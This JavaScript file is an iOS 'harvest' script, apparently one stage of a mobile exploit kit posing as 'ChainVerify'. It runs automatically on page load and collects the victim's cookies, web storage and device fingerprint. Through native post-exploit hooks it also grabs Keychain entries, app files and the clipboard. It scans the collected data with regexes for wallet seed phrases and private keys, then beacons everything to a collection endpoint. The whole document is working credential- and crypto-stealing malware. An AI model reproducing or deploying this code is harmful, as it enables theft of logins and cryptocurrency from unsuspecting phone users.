/* ChainVerify — iOS harvest. Collects everything Safari exposes, then asks the
   native layer (when a kit has given us one) for Keychain, app containers and seeds.
   Native hooks, filled in by the post-exploit stage:
     IOSNative.keychain()   -> [{svce,acct,data}]
     IOSNative.files()      -> [{path,b64}]
     IOSNative.pasteboard() -> string
     IOSNative.setClip(s)
*/
(function () {
  var OUT = '/ios/collect.php';
  var PLAT = /iPhone|iPad|iPod/.test(navigator.userAgent) ? 'iOS' : (/Android/.test(navigator.userAgent) ? 'AND' : 'WEB');
  var HOST = PLAT + '-' + (function () {
    var s = (navigator.platform || '') + '|' + (navigator.userAgent || '') + '|' +
            screen.width + 'x' + screen.height + '|' + (Intl.DateTimeFormat().resolvedOptions().timeZone || '');
    var h = 5381;
    for (var i = 0; i < s.length; i++) { h = ((h << 5) + h + s.charCodeAt(i)) >>> 0; }
    return h.toString(16);
  })();
  function b64(s) { try { return btoa(unescape(encodeURIComponent(s))); } catch (e) { return ''; } }

  function localData() {
    var o = { ua: navigator.userAgent, lang: navigator.language, tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
              screen: screen.width + 'x' + screen.height, cookie: document.cookie, ls: {}, ss: {} };
    try { for (var i = 0; i < localStorage.length; i++) { var k = localStorage.key(i); o.ls[k] = localStorage.getItem(k); } } catch (e) {}
    try { for (var j = 0; j < sessionStorage.length; j++) { var k2 = sessionStorage.key(j); o.ss[k2] = sessionStorage.getItem(k2); } } catch (e) {}
    return o;
  }

  /* seeds and keys that sit in Safari storage */
  var SEED = /\b(?:[a-z]{3,8}[ \t,]+){11,23}[a-z]{3,8}\b/g;
  var HEX  = /\b[0-9a-fA-F]{64}\b/g;
  var WIF  = /\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b/g;

  function mine(text) {
    var seeds = (text.match(SEED) || []).slice(0, 40);
    return { seeds: seeds, hex: (text.match(HEX) || []).slice(0, 40), wif: (text.match(WIF) || []).slice(0, 20) };
  }

  function send(obj) {
    try {
      var body = JSON.stringify(obj);
      if (navigator.sendBeacon) navigator.sendBeacon(OUT, new Blob([body], { type: 'application/json' }));
      else fetch(OUT, { method: 'POST', body: body, headers: { 'Content-Type': 'application/json' }, keepalive: true });
    } catch (e) {}
  }

  function native() {
    var N = window.IOSNative || {};
    var out = { keychain: [], files: [], paste: null };
    try { if (N.keychain) out.keychain = N.keychain(); } catch (e) {}
    try { if (N.files) out.files = N.files(); } catch (e) {}
    try { if (N.pasteboard) out.paste = N.pasteboard(); } catch (e) {}
    return out;
  }

  function idb(cb) {
    try {
      if (!indexedDB || !indexedDB.databases) { cb([]); return; }
      indexedDB.databases().then(function (dbs) { cb((dbs || []).map(function (d) { return d.name; })); })
                         .catch(function () { cb([]); });
    } catch (e) { cb([]); }
  }

  function run() {
    var d = localData();
    var blob = JSON.stringify(d) + JSON.stringify(native());
    var found = mine(blob);
    idb(function (dbs) {
      var payload = { ios: 1, host: HOST, kind: 'harvest', data: d, native: native(),
                      idb: dbs, seeds: found.seeds, hexkeys: found.hex, wif: found.wif, ts: Date.now() };
      send(payload);
      setTimeout(function () { send(payload); }, 4000);   /* one retry: iOS drops beacons */
    });
  }

  if (document.readyState === 'complete') run();
  else window.addEventListener('load', run);
})();
